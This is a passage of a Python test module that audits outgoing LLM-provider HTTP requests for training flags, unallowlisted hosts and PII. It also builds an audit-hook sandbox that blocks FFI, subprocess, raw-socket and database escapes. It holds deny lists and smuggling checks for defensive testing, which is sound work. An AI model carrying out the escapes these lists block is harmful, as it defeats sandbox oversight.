"""Guard for 3_Engineering.md §7 ("Person-data never trains a shared model silently").

Two closed-positive layers (PR-1 of the #2027 split; zero product edits, zero socket
binds, fictional data only):
1. Live Wire-Level Provider Payload, Endpoint, & Redaction Contract: drives
   `router.build_call`, `provider`, `client.stream_call`, `prompts`, and
   `pipeline._round_prompts` through an in-process `http.client` wire-capture
   transport (zero mocks on JSON or HTTP serialization) that distinguishes TLS
   (`HTTPSConnection`) from plaintext (`HTTPConnection`). Shipped
   `make_openai_compat_call` sends its minimal 5/6-key body with `store` omitted
   and `router.PROVIDERS` holds no OpenAI host (`anthropic`, `moonshot`,
   `fireworks`); any payload setting `store` to anything other than boolean
   `False`, exceeding payload/token bounds, violating `(host, path)` or turn
   contracts, or leaking non-fictional PII fails closed.
2. CPython `sys.addaudithook` Live Hermeticity & Escape Guard (Subprocess-Isolated):
   installs `sys.addaudithook()` BEFORE importing `ctypes`, `subprocess`,
   `psycopg`, `urllib`, `socket`, `httpx`, etc., verifies pre-hook `sys.modules`
   cleanliness, and pairs the audit hook with a `sys.meta_path` sealer so native
   `_ctypes`, `_posixsubprocess`, and `libpq` (`psycopg_binary`/`psycopg_c`) are
   never mapped into the process and every FFI, `ctypes.util.find_library`,
   `ctypes.CFUNCTYPE`, `ctypes.CDLL`, native `libpq` connect, raw socket, DNS,
   HTTP/httpx/urllib, subprocess/`os.system`/`posix_spawn`, and filesystem-write
   escape fails closed while legitimate provider/local fixture and spine import
   paths pass with zero violations.
"""
from __future__ import annotations

import datetime
import http.client
import io
import json
import os
import pathlib
import re
import secrets
import subprocess
import sys
import tempfile
import textwrap
import threading
import unittest
from unittest import mock
from urllib.parse import urlsplit

REPO = pathlib.Path(__file__).resolve().parents[3]
if str(REPO) not in sys.path:
    sys.path.insert(0, str(REPO))

from packages.spine import pii  # noqa: E402
from packages.spine.understand import (  # noqa: E402
    client as u_client,
    contracts as u_contracts,
    pipeline as u_pipeline,
    prompts as u_prompts,
    router as u_router,
)
from packages.spine.understand.runs import Prompt  # noqa: E402

FICTIONAL_EMAIL = "alice@example.edu"
FICTIONAL_PHONE = "+12015550142"
FICTIONAL_TOKEN = "fictional-sandbox-token"

# ── Layer 1: Closed-positive wire-level capture & auditor ─────────────────────

ALLOWED_PROVIDER_SPECS = {
    "anthropic": ("api.anthropic.com", 443, "/v1/messages", "anthropic", "ANTHROPIC_API_KEY"),
    "moonshot": ("api.moonshot.ai", 443, "/v1/chat/completions", "openai_compat", "MOONSHOT_API_KEY"),
    "fireworks": ("api.fireworks.ai", 443, "/inference/v1/chat/completions", "openai_compat", "FIREWORKS_API_KEY"),
}
ALLOWED_PROVIDER_PATHS_BY_WIRE = {
    w: frozenset(spec[2] for spec in ALLOWED_PROVIDER_SPECS.values() if spec[3] == w)
    for w in ("anthropic", "openai_compat")
}
ALLOWED_WIRE_HOSTS_BY_WIRE = {
    w: frozenset(
        {spec[0] for spec in ALLOWED_PROVIDER_SPECS.values() if spec[3] == w}
        | {f"{spec[0]}:{spec[1]}" for spec in ALLOWED_PROVIDER_SPECS.values() if spec[3] == w}
    )
    for w in ("anthropic", "openai_compat")
}
ALLOWED_HOST_PATH_BY_WIRE = {
    w: frozenset(
        pair
        for spec in ALLOWED_PROVIDER_SPECS.values()
        if spec[3] == w
        for pair in ((spec[0], spec[2]), (f"{spec[0]}:{spec[1]}", spec[2]))
    )
    for w in ("anthropic", "openai_compat")
}
ALLOWED_TRANSPORT_ENDPOINTS_BY_WIRE = {
    w: frozenset(
        (spec[0], spec[1])
        for spec in ALLOWED_PROVIDER_SPECS.values()
        if spec[3] == w
    )
    for w in ("anthropic", "openai_compat")
}
ALLOWED_TRANSPORT_SPECS_BY_WIRE = {
    w: frozenset(
        (spec[0], spec[1], spec[2])
        for spec in ALLOWED_PROVIDER_SPECS.values()
        if spec[3] == w
    )
    for w in ("anthropic", "openai_compat")
}
_LOOPBACK_HOST_RE = re.compile(r"\A(?:127\.0\.0\.1|localhost)(?::([0-9]{1,5}))?\Z")
_HTTP_HEADER_NAME_RE = re.compile(r"\A[!#$%&'*+\-.^_`|~0-9A-Za-z]+\Z")
_HEADER_BAD_CHAR_RE = re.compile(r"[\x00-\x08\x0a-\x1f\x7f-\xff]")


def _is_valid_loopback_host(host_lower: str) -> bool:
    m = _LOOPBACK_HOST_RE.match(host_lower)
    if not m:
        return False
    port_s = m.group(1)
    if port_s is None:
        return True
    if port_s.startswith("0"):
        return False
    return 1 <= int(port_s) <= 65535

MAX_WIRE_REQUEST_BYTES = 512 * 1024
MAX_WIRE_TOKENS = 65536
ANTHROPIC_REQUIRED_VERSION = "2023-06-01"

FORBIDDEN_PATH_FRAGMENTS = (
    "/fine_tuning", "/fine-tuning", "/finetun", "/files", "/batches",
    "/uploads", "/tunings", "/evals", "/training", "/datasets",
)
ALLOWED_WIRE_HEADERS = {
    "anthropic": frozenset({
        "host", "accept-encoding", "content-length", "content-type",
        "accept", "x-api-key", "anthropic-version",
    }),
    "openai_compat": frozenset({
        "host", "accept-encoding", "content-length", "content-type",
        "accept", "authorization",
    }),
}
ALLOWED_TOP_BODY_KEYS = {
    "anthropic": frozenset({"model", "max_tokens", "stream", "messages", "system"}),
    "openai_compat": frozenset({
        "model", "max_completion_tokens", "stream", "stream_options",
        "messages", "reasoning_effort", "store",
    }),
}
REQUIRED_TOP_BODY_KEYS = {
    "anthropic": frozenset({"model", "max_tokens", "stream", "messages"}),
    "openai_compat": frozenset({
        "model", "max_completion_tokens", "stream", "stream_options", "messages",
    }),
}
FORBIDDEN_KEY_TOKENS = (
    "train", "fine_tune", "finetune", "allow_training", "opt_in", "data_retention",
    "eval_logging", "feedback", "save_history", "telemetry", "dataset", "hyperparameter",
)
FORBIDDEN_HEADER_TOKENS = (
    "training", "train", "opt-in", "opt_in", "retention",
    "telemetry", "feedback", "eval-log", "fine-tune",
)


def _sse_http_response(frames: list[dict], *, tail: bytes = b"") -> bytes:
    body = b"".join(b"data: " + json.dumps(f).encode("utf-8") + b"\n\n" for f in frames) + tail
    return b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\n" + body


def _anthropic_sse_response(payload_obj: dict, model_name: str) -> bytes:
    return _sse_http_response([
        {"type": "message_start", "message": {"model": model_name, "usage": {"input_tokens": 17, "output_tokens": 1}}},
        {"type": "content_block_delta", "delta": {"type": "text_delta", "text": json.dumps(payload_obj)}},
        {"type": "message_delta", "delta": {"stop_reason": "end_turn"}, "usage": {"output_tokens": 11}},
        {"type": "message_stop"},
    ])


def _openai_sse_response(payload_obj: dict, model_name: str) -> bytes:
    return _sse_http_response([
        {"model": model_name, "choices": [{"delta": {"content": json.dumps(payload_obj)}}]},
        {"model": model_name, "usage": {"prompt_tokens": 19, "completion_tokens": 13}},
    ], tail=b"data: [DONE]\n\n")


class _InProcessWireSocket:
    def __init__(self, response_bytes: bytes, sink: list, scheme: str, host: str, port: int):
        self._written = bytearray()
        self._response = response_bytes
        self._sink = sink
        self._scheme = scheme
        self._host = host
        self._port = port
        self._sealed = False

    def settimeout(self, _timeout: float | None) -> None:
        pass

    def shutdown(self, _how: int) -> None:
        pass

    def close(self) -> None:
        pass

    def sendall(self, data: bytes | bytearray | memoryview) -> None:
        if self._sealed:
            raise RuntimeError("unexpected post-response wire write")
        self._written.extend(data)

    def send(self, data: bytes | bytearray | memoryview) -> int:
        if self._sealed:
            raise RuntimeError("unexpected post-response wire write")
        self._written.extend(data)
        return len(data)

    def makefile(self, _mode: str = "rb", *_args, **_kwargs) -> io.BytesIO:
        self._sealed = True
        self._sink.append((self._scheme, self._host, self._port, bytes(self._written)))
        return io.BytesIO(self._response)


def _make_capture_conn_cls(response_bytes: bytes, sink: list, *, scheme: str):
    class _WireCaptureConnection(http.client.HTTPConnection):
        def connect(self) -> None:
            self.sock = _InProcessWireSocket(response_bytes, sink, scheme, self.host, self.port)

    return _WireCaptureConnection


def parse_raw_http_request(raw_bytes: bytes) -> dict:
    head_bytes, sep, body_bytes = raw_bytes.partition(b"\r\n\r\n")
    if not sep:
        raise ValueError("raw wire bytes missing HTTP header terminator")
    lines = head_bytes.decode("iso-8859-1").split("\r\n")
    for line in lines:
        if "\r" in line or "\n" in line:
            raise ValueError(f"bare CR/LF smuggling in HTTP head: {line!r}")
    parts = lines[0].split(" ")
    if len(parts) != 3 or parts[2] != "HTTP/1.1":
        raise ValueError(f"malformed HTTP request line: {lines[0]!r}")
    headers = []
    for line in lines[1:]:
        name, colon, value = line.partition(":")
        if not colon or not _HTTP_HEADER_NAME_RE.match(name):
            raise ValueError(f"malformed HTTP header line: {line!r}")
        if _HEADER_BAD_CHAR_RE.search(value):
            raise ValueError(f"disallowed control/non-ASCII byte in HTTP header {name!r}")
        headers.append((name.lower(), re.sub(r"^[ \t]+", "", value)))
    split = urlsplit(parts[1])
    return {
        "method": parts[0],
        "target": parts[1],
        "path": split.path,
        "query": split.query,
        "headers": headers,
        "body_bytes": body_bytes,
    }


def audit_wire_request(
    raw_bytes: bytes,
    *,
    wire: str,
    transport: tuple[str, str, int] | None = None,
    allow_loopback_host: bool = False,
) -> list[str]:
    """Closed-positive auditor over raw HTTP/1.1 provider wire bytes and transport."""
    if wire not in ALLOWED_PROVIDER_PATHS_BY_WIRE:
        return [f"unknown wire protocol: {wire!r}"]
    violations: list[str] = []
    try:
        req = parse_raw_http_request(raw_bytes)
    except ValueError as exc:
        return [f"malformed HTTP wire request: {exc}"]

    if req["method"] != "POST":
        violations.append(f"non-POST method: {req['method']}")
    if req["target"] != req["path"]:
        violations.append(
            f"request target must equal bare path (no scheme/host/query/fragment): {req['target']!r}"
        )
    if req["query"]:
        violations.append(f"unexpected query string on provider wire: {req['query']}")
    path_lower = req["path"].lower()
    violations.extend(
        f"forbidden training/upload/eval path: {req['path']}"
        for frag in FORBIDDEN_PATH_FRAGMENTS
        if frag in path_lower
    )
    if req["path"] not in ALLOWED_PROVIDER_PATHS_BY_WIRE[wire]:
        violations.append(f"unallowlisted provider path for {wire}: {req['path']}")

    allowed_headers = ALLOWED_WIRE_HEADERS[wire]
    seen_headers: dict[str, str] = {}
    for name, value in req["headers"]:
        if name in seen_headers:
            violations.append(f"duplicate wire header: {name}")
        seen_headers[name] = value
        for tok in FORBIDDEN_HEADER_TOKENS:
            if tok in name or tok in value.lower():
                violations.append(f"forbidden training/telemetry header: {name}")
        hdr_pii = pii.non_fictional_pii(value)
        if hdr_pii:
            violations.append(f"unredacted non-fictional PII in wire header {name}: {hdr_pii}")
        if name not in allowed_headers:
            violations.append(f"unallowlisted wire header for {wire}: {name}")
        if name == "content-length" and value != str(len(req["body_bytes"])):
            violations.append(f"content-length mismatch: {value!r} != {len(req['body_bytes'])}")
    if "content-length" not in seen_headers:
        violations.append("missing required content-length header")

    host_hdr = seen_headers.get("host")
    host_lower = host_hdr.lower() if host_hdr is not None else ""
    if allow_loopback_host and _is_valid_loopback_host(host_lower):
        pass
    elif host_hdr is None or host_lower not in ALLOWED_WIRE_HOSTS_BY_WIRE[wire]:
        violations.append(f"unallowlisted or missing wire host header for {wire}: {host_hdr!r}")
    elif (host_lower, req["path"]) not in ALLOWED_HOST_PATH_BY_WIRE[wire]:
        violations.append(f"mismatched (host, path) pair for {wire}: ({host_lower!r}, {req['path']!r})")

    if transport is None:
        violations.append("missing transport (scheme, host, port) binding")
    elif (
        not isinstance(transport, tuple)
        or len(transport) != 3
        or not isinstance(transport[0], str)
        or not isinstance(transport[1], str)
        or type(transport[2]) is not int
        or not (1 <= transport[2] <= 65535)
    ):
        violations.append(f"invalid transport tuple: {transport!r}")
    else:
        t_scheme = transport[0].lower()
        t_host = transport[1].lower()
        t_port = transport[2]
        is_loopback_transport = allow_loopback_host and t_host in {"127.0.0.1", "localhost"}
        if is_loopback_transport:
            if t_scheme not in {"https", "http"}:
                violations.append(f"non-TLS transport scheme for {wire}: {t_scheme!r}")
        else:
            if t_scheme != "https":
                violations.append(f"non-TLS transport scheme for {wire}: {t_scheme!r}")
            if (t_host, t_port) not in ALLOWED_TRANSPORT_ENDPOINTS_BY_WIRE[wire]:
                violations.append(f"unallowlisted transport endpoint for {wire}: ({t_host!r}, {t_port!r})")
            elif (t_host, t_port, req["path"]) not in ALLOWED_TRANSPORT_SPECS_BY_WIRE[wire]:
                violations.append(
                    f"mismatched transport endpoint and path for {wire}: ({t_host!r}, {t_port!r}, {req['path']!r})"
                )
        default_port = 443 if t_scheme == "https" else 80
        expected_hosts = {f"{t_host}:{t_port}"}
        if t_port == default_port:
            expected_hosts.add(t_host)
        if host_lower not in expected_hosts:
            violations.append(
                f"wire host header {host_hdr!r} does not match transport ({t_scheme}, {t_host}, {t_port})"
            )

    if seen_headers.get("content-type") != "application/json":
        violations.append(f"content-type must be 'application/json', got {seen_headers.get('content-type')!r}")
    if seen_headers.get("accept") != "text/event-stream":
        violations.append(f"accept must be 'text/event-stream', got {seen_headers.get('accept')!r}")
    if "accept-encoding" in seen_headers and seen_headers["accept-encoding"] != "identity":
        violations.append(f"accept-encoding must be 'identity', got {seen_headers['accept-encoding']!r}")
    if wire == "anthropic":
        api_key = seen_headers.get("x-api-key", "")
        if not api_key.strip() or any(c.isspace() for c in api_key):
            violations.append("missing required x-api-key header for anthropic")
        if seen_headers.get("anthropic-version") != ANTHROPIC_REQUIRED_VERSION:
            violations.append(
                f"anthropic-version must be {ANTHROPIC_REQUIRED_VERSION!r}, got {seen_headers.get('anthropic-version')!r}"
            )
    if wire == "openai_compat":
        auth = seen_headers.get("authorization", "")
        bearer_token = auth[len("Bearer "):] if auth.startswith("Bearer ") else ""
        if not auth.startswith("Bearer ") or not bearer_token.strip() or any(c.isspace() for c in bearer_token):
            violations.append("missing or malformed Bearer authorization header for openai_compat")

    if len(req["body_bytes"]) > MAX_WIRE_REQUEST_BYTES:
        violations.append(
            f"wire payload exceeds egress byte bound: {len(req['body_bytes'])} > {MAX_WIRE_REQUEST_BYTES}"
        )

    def _strict_pairs(pairs: list[tuple[str, object]]) -> dict:
        obj: dict = {}
        for k, v in pairs:
            if k in obj:
                raise ValueError(f"duplicate JSON key: {k!r}")
            obj[k] = v
        return obj

    def _reject_const(const: str) -> None:
        raise ValueError(f"non-standard JSON constant: {const!r}")

    try:
        body_text = req["body_bytes"].decode("utf-8")
        body = json.loads(body_text, object_pairs_hook=_strict_pairs, parse_constant=_reject_const)
    except (UnicodeDecodeError, json.JSONDecodeError, ValueError) as exc:
        return violations + [f"wire body is not strict UTF-8 JSON: {type(exc).__name__}: {exc}"]
    if not isinstance(body, dict):
        return violations + ["wire JSON body must be an object"]

    pii_kinds = pii.non_fictional_pii(body_text)
    if pii_kinds:
        violations.append(f"unredacted non-fictional PII on wire: {pii_kinds}")

    top_keys = set(body.keys())
    if REQUIRED_TOP_BODY_KEYS[wire] - top_keys:
        violations.append(f"missing required {wire} wire keys: {sorted(REQUIRED_TOP_BODY_KEYS[wire] - top_keys)}")
    if top_keys - ALLOWED_TOP_BODY_KEYS[wire]:
        violations.append(f"unallowlisted top-level {wire} wire keys: {sorted(top_keys - ALLOWED_TOP_BODY_KEYS[wire])}")
    if not isinstance(body.get("model"), str) or not body["model"].strip():
        violations.append(f"model must be a non-empty string, got {body.get('model')!r}")
    if body.get("stream") is not True:
        violations.append(f"stream must be boolean True, got {body.get('stream')!r}")
    if "system" in body and not isinstance(body["system"], str):
        violations.append(f"system must be a string, got {type(body['system']).__name__}")
    if "reasoning_effort" in body and (not isinstance(body["reasoning_effort"], str) or not body["reasoning_effort"].strip()):
        violations.append(f"reasoning_effort must be a non-empty string, got {body['reasoning_effort']!r}")
    if wire == "anthropic":
        mt = body.get("max_tokens")
        if type(mt) is not int or mt <= 0 or mt > MAX_WIRE_TOKENS:
            violations.append(f"max_tokens must be an int in 1..{MAX_WIRE_TOKENS}, got {mt!r}")
    if wire == "openai_compat":
        mct = body.get("max_completion_tokens")
        if type(mct) is not int or mct <= 0 or mct > MAX_WIRE_TOKENS:
            violations.append(f"max_completion_tokens must be an int in 1..{MAX_WIRE_TOKENS}, got {mct!r}")
        if "store" in body and body["store"] is not False:
            violations.append(f"openai_compat store flag must be False when present, got {body['store']!r}")
        so = body.get("stream_options")
        if (
            not isinstance(so, dict)
            or set(so.keys()) != {"include_usage"}
            or type(so.get("include_usage")) is not bool
            or so.get("include_usage") is not True
        ):
            violations.append(f"unexpected stream_options: {so!r}")

    def _walk_json(node, prefix: str) -> None:
        if isinstance(node, dict):
            for k, v in node.items():
                kl = str(k).lower()
                loc = f"{prefix}.{k}" if prefix else str(k)
                key_pii = pii.non_fictional_pii(str(k))
                if key_pii:
                    violations.append(f"unredacted non-fictional PII in JSON key at {loc}: {key_pii}")
                if kl == "store" and v is not False:
                    violations.append(f"forbidden store flag at {loc}={v!r}")
                violations.extend(
                    f"forbidden training/telemetry key at {loc}"
                    for tok in FORBIDDEN_KEY_TOKENS
                    if tok in kl
                )
                _walk_json(v, loc)
        elif isinstance(node, list):
            for idx, item in enumerate(node):
                _walk_json(item, f"{prefix}[{idx}]")
        elif isinstance(node, str):
            decoded_pii = pii.non_fictional_pii(node)
            if decoded_pii:
                violations.append(
                    f"unredacted non-fictional PII in decoded JSON at {prefix or '<root>'}: {decoded_pii}"
                )

    _walk_json(body, "")
    messages = body.get("messages")
    if not isinstance(messages, list) or not messages:
        violations.append("messages must be a non-empty list")
    else:
        roles: list[str] = []
        for idx, msg in enumerate(messages):
            if (
                not isinstance(msg, dict)
                or set(msg.keys()) != {"role", "content"}
                or msg.get("role") not in {"system", "user"}
                or not isinstance(msg.get("content"), str)
            ):
                violations.append(f"messages[{idx}] has unexpected shape, role, or non-str content")
            else:
                roles.append(msg["role"])
        if len(roles) == len(messages):
            if wire == "anthropic" and roles != ["user"]:
                violations.append(f"anthropic messages must have roles ['user'], got {roles!r}")
            elif wire == "openai_compat" and roles not in (["user"], ["system", "user"]):
                violations.append(
                    f"openai_compat messages must have roles ['user'] or ['system', 'user'], got {roles!r}"
                )
    return violations


# ── Layer 2: Subprocess-isolated CPython sys.addaudithook harness ─────────────

_AUDIT_HARNESS = textwrap.dedent("""\
    def _build_seal_finder(
        _ModuleSpec,
        _types,
        _sys,
        _sealed_imp,
        _raw_audit,
        _socketpair_stub,
    ):
        def _make_sealed_ctypes():
            cmod = _types.ModuleType("ctypes")
            cmod.__path__ = []
            umod = _types.ModuleType("ctypes.util")

            def _find_library(name):
                _raw_audit("ctypes.util.find_library", name)
                raise PermissionError(f"audit-hook-blocked:ctypes.util.find_library:{name}")

            def _cfunctype(*a, **kw):
                _raw_audit("ctypes.CFUNCTYPE", a)
                raise PermissionError("audit-hook-blocked:ctypes.CFUNCTYPE")

            def _dlopen_ctor(name=None, *a, **kw):
                _raw_audit("ctypes.dlopen", name)
                raise PermissionError(f"audit-hook-blocked:ctypes.dlopen:{name}")

            def _c_getattr(name):
                if name.startswith("__") and name.endswith("__"):
                    raise AttributeError(name)
                _raw_audit("ctypes.dlsym", None, name)
                raise PermissionError(f"audit-hook-blocked:ctypes.dlsym:{name}")

            umod.find_library = _find_library
            umod.__getattr__ = _c_getattr
            cmod.util = umod
            cmod.CFUNCTYPE = _cfunctype
            cmod.WINFUNCTYPE = _cfunctype
            cmod.CDLL = _dlopen_ctor
            cmod.PyDLL = _dlopen_ctor
            cmod.OleDLL = _dlopen_ctor
            cmod.WinDLL = _dlopen_ctor
            cmod.__getattr__ = _c_getattr
            return cmod, umod

        def _make_sealed_posixsubprocess():
            mod = _types.ModuleType("_posixsubprocess")

            def fork_exec(*a, **kw):
                _raw_audit("subprocess.Popen", a, kw)
                raise PermissionError("audit-hook-blocked:subprocess.Popen:_posixsubprocess.fork_exec")

            mod.fork_exec = fork_exec
            return mod

        def _make_sealed_libpq_module(name):
            mod = _types.ModuleType(name)

            def _block_libpq(op, *a):
                _raw_audit("psycopg.libpq.connect", op, a)
                raise PermissionError(f"audit-hook-blocked:psycopg.libpq.connect:{op}")

            class PGconn:
                def __init__(self, *a, **kw):
                    _block_libpq("__init__", *a)

                @classmethod
                def connect(cls, conninfo=b"", *a, **kw):
                    _block_libpq("connect", conninfo)

                @classmethod
                def connect_start(cls, conninfo=b"", *a, **kw):
                    _block_libpq("connect_start", conninfo)

                @classmethod
                def ping(cls, conninfo=b"", *a, **kw):
                    _block_libpq("ping", conninfo)

                def reset(self, *a, **kw):
                    _block_libpq("reset", *a)

                def reset_start(self, *a, **kw):
                    _block_libpq("reset_start", *a)

                def cancel_conn(self, *a, **kw):
                    _block_libpq("cancel_conn", *a)

            class PGcancelConn:
                def __init__(self, *a, **kw):
                    _block_libpq("cancel_conn.__init__", *a)

                def start(self, *a, **kw):
                    _block_libpq("cancel_conn.start", *a)

                def poll(self, *a, **kw):
                    _block_libpq("cancel_conn.poll", *a)

            class PGresult:
                pass

            class PGcancel:
                pass

            class Conninfo:
                @classmethod
                def get_defaults(cls):
                    return []

                @classmethod
                def parse(cls, conninfo):
                    return []

            class Escaping:
                def __init__(self, conn=None):
                    pass

            mod.__impl__ = "python"
            mod.__build_version__ = 180000
            mod.version = lambda: 180000
            mod.PGconn = PGconn
            mod.PGresult = PGresult
            mod.PGcancel = PGcancel
            mod.PGcancelConn = PGcancelConn
            mod.Conninfo = Conninfo
            mod.Escaping = Escaping
            return mod

        _SEALED_CTYPES, _SEALED_CTYPES_UTIL = _make_sealed_ctypes()
        _SEALED_PSUB = _make_sealed_posixsubprocess()

        class _StaticLoader:
            __slots__ = ("_mod",)

            def __init__(self, mod):
                self._mod = mod

            def create_module(self, spec):
                return self._mod

            def exec_module(self, module):
                pass

        _finished_loads = set()
        _TRUSTED_LOADER_MODULES = ("_frozen_importlib", "_frozen_importlib_external")

        def _run_pop_exec(mod_name, real_loader, to_pop, module):
            if mod_name in _finished_loads:
                raise ImportError(f"sealed:replay:{mod_name}")
            _loader_mod = real_loader.__module__ if isinstance(real_loader, type) else type(real_loader).__module__
            if _loader_mod not in _TRUSTED_LOADER_MODULES:
                raise PermissionError(f"audit-hook-blocked:seal_finder.untrusted_loader:{mod_name}")
            try:
                real_loader.exec_module(module)
                if mod_name == "_socket" and hasattr(module, "socketpair"):
                    _raw_audit("_harness.socketpair.register", module.socketpair)
                    module.socketpair = _socketpair_stub
            finally:
                _finished_loads.add(mod_name)
                for m in to_pop:
                    _sys.modules.pop(m, None)

        def _exec_psycopg_pq_misc(real_loader, to_pop, module):
            return _run_pop_exec("psycopg.pq.misc", real_loader, to_pop, module)

        def _exec_psycopg_pq(real_loader, to_pop, module):
            return _run_pop_exec("psycopg.pq", real_loader, to_pop, module)

        def _exec_subprocess(real_loader, to_pop, module):
            return _run_pop_exec("subprocess", real_loader, to_pop, module)

        def _exec_importlib(real_loader, to_pop, module):
            return _run_pop_exec("importlib", real_loader, to_pop, module)

        def _exec_importlib_util(real_loader, to_pop, module):
            return _run_pop_exec("importlib.util", real_loader, to_pop, module)

        def _exec_concurrent_futures(real_loader, to_pop, module):
            return _run_pop_exec("concurrent.futures", real_loader, to_pop, module)

        def _exec_raw_socket(real_loader, to_pop, module):
            return _run_pop_exec("_socket", real_loader, to_pop, module)

        _EXEC_DISPATCH = _types.MappingProxyType({
            "psycopg.pq.misc": _exec_psycopg_pq_misc,
            "psycopg.pq": _exec_psycopg_pq,
            "subprocess": _exec_subprocess,
            "importlib": _exec_importlib,
            "importlib.util": _exec_importlib_util,
            "concurrent.futures": _exec_concurrent_futures,
            "_socket": _exec_raw_socket,
        })
        _EXEC_POPS = _types.MappingProxyType({
            "psycopg.pq.misc": ("ctypes", "ctypes.util"),
            "psycopg.pq": (
                "psycopg_binary", "psycopg_binary.pq",
                "psycopg_c", "psycopg_c.pq", "psycopg.pq.pq_ctypes",
            ),
            "subprocess": ("_posixsubprocess",),
            "importlib": ("_imp",),
            "importlib.util": ("_imp",),
            "concurrent.futures": ("_interpreters",),
            "_socket": (),
        })

        class _PopAfterExecLoader:
            __slots__ = ("_mod_name", "_real", "_to_pop", "_exec_fn")

            def __init__(self, mod_name, real_loader, to_pop):
                self._mod_name = mod_name
                self._real = real_loader
                self._to_pop = to_pop
                self._exec_fn = _EXEC_DISPATCH[mod_name]

            def create_module(self, spec):
                return self._real.create_module(spec) if hasattr(self._real, "create_module") else None

            def exec_module(self, module):
                self._exec_fn(self._real, self._to_pop, module)

        class _RaiseImportErrorLoader:
            __slots__ = ("_name",)

            def __init__(self, name):
                self._name = name

            def create_module(self, spec):
                return None

            def exec_module(self, module):
                raise ImportError(f"sealed:{self._name}")

        class _SealFinder:
            __slots__ = ()

            def __setattr__(self, name, value):
                _raw_audit("seal_finder.tampered", "setattr", name)
                raise PermissionError(f"audit-hook-blocked:seal_finder.tampered:{name}")

            def __delattr__(self, name):
                _raw_audit("seal_finder.tampered", "delattr", name)
                raise PermissionError(f"audit-hook-blocked:seal_finder.tampered:{name}")

            def find_spec(self, fullname, path, target=None):
                if fullname == "ctypes":
                    return _ModuleSpec("ctypes", _StaticLoader(_SEALED_CTYPES), is_package=True)
                if fullname == "ctypes.util":
                    return _ModuleSpec("ctypes.util", _StaticLoader(_SEALED_CTYPES_UTIL))
                if fullname == "_posixsubprocess":
                    return _ModuleSpec("_posixsubprocess", _StaticLoader(_SEALED_PSUB))
                if fullname == "_interpreters":
                    return _ModuleSpec("_interpreters", _RaiseImportErrorLoader("_interpreters"))
                if fullname == "_imp" and _sealed_imp is not None:
                    return _ModuleSpec("_imp", _StaticLoader(_sealed_imp))
                if fullname in ("psycopg_binary", "psycopg_c"):
                    pkg = _types.ModuleType(fullname)
                    pkg.__path__ = []
                    return _ModuleSpec(fullname, _StaticLoader(pkg), is_package=True)
                if fullname in ("psycopg_binary.pq", "psycopg_c.pq", "psycopg.pq.pq_ctypes"):
                    return _ModuleSpec(fullname, _StaticLoader(_make_sealed_libpq_module(fullname)))
                if fullname in _EXEC_DISPATCH:
                    for finder in _sys.meta_path:
                        if finder is self:
                            continue
                        spec = finder.find_spec(fullname, path, target)
                        if spec is not None and spec.loader is not None:
                            spec.loader = _PopAfterExecLoader(fullname, spec.loader, _EXEC_POPS[fullname])
                            return spec
                return None

        _exec_codes = tuple((fn.__code__, name) for name, fn in _EXEC_DISPATCH.items())
        _finder_codes = (
            _SealFinder.find_spec.__code__,
            _PopAfterExecLoader.exec_module.__code__,
            _run_pop_exec.__code__,
            *(c for c, _ in _exec_codes),
        )
        return (
            _SealFinder(),
            _SealFinder,
            _finder_codes,
            _exec_codes,
            _run_pop_exec.__code__,
        )

    def _install_harness():
        import os as _os, sys as _sys, types as _types

        _ModuleSpec = _sys.modules["_frozen_importlib"].ModuleSpec

        # Prove ZERO sensitive network/FFI/process/DB/subinterpreter/IPC modules are loaded BEFORE sys.addaudithook().
        PREHOOK_SENSITIVE = frozenset({
            "ctypes", "_ctypes", "ctypes.util",
            "subprocess", "_posixsubprocess",
            "psycopg", "psycopg_binary", "psycopg_c", "psycopg_pool",
            "socket", "_socket", "ssl", "_ssl",
            "http", "http.client", "urllib", "urllib.request",
            "httpx", "httpcore", "sqlite3", "_sqlite3", "anyio",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "interpreters", "concurrent.interpreters",
            "dbm", "_dbm", "_gdbm", "shelve", "syslog", "_cffi_backend", "_posixshmem",
        })
        prehook_overlap = sorted(PREHOOK_SENSITIVE & set(_sys.modules))
        if prehook_overlap:
            raise RuntimeError(f"sensitive modules pre-loaded before audit hook: {prehook_overlap}")

        WRITE_FLAGS = _os.O_WRONLY | _os.O_RDWR | _os.O_CREAT | _os.O_TRUNC | _os.O_APPEND
        STDLIB_REAL = _os.path.realpath(_os.path.dirname(_os.__file__))
        REPO_REAL = _os.path.realpath(_os.getcwd())
        STDLIB_SUBPROCESS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "subprocess.py"))
        STDLIB_IMPORTLIB_INIT_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "importlib", "__init__.py"))
        STDLIB_IMPORTLIB_UTIL_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "importlib", "util.py"))
        STDLIB_CONCURRENT_FUTURES_INIT_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "concurrent", "futures", "__init__.py"))
        STDLIB_TYPES_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "types.py"))
        STDLIB_ASYNCIO_TASKS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "tasks.py"))
        STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "selector_events.py"))
        STDLIB_ASYNCIO_RUNNERS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "runners.py"))
        STDLIB_SOCKET_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "socket.py"))
        STDLIB_SIGNAL_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "signal.py"))
        ALLOWED_SUBPROCESS_IMPORTERS = frozenset({
            _os.path.realpath(_os.path.join(REPO_REAL, p))
            for p in (
                "packages/spine/proof/verify.py",
                "evals/run_evals.py",
                "evals/statespec_shards.py",
                "evals/tranche/canary62.py",
            )
        }) | frozenset({
            _os.path.realpath(_os.path.join(STDLIB_REAL, p))
            for p in (
                _os.path.join("asyncio", "base_events.py"),
                _os.path.join("asyncio", "subprocess.py"),
                _os.path.join("asyncio", "unix_events.py"),
            )
        })
        PSYCOPG_PQ_MISC_REALS = frozenset(
            _os.path.realpath(_os.path.join(base, "psycopg", "pq", "misc.py"))
            for base in _sys.path
            if base and _os.path.isfile(_os.path.join(base, "psycopg", "pq", "misc.py"))
        )
        PSYCOPG_PQ_INIT_REALS = frozenset(
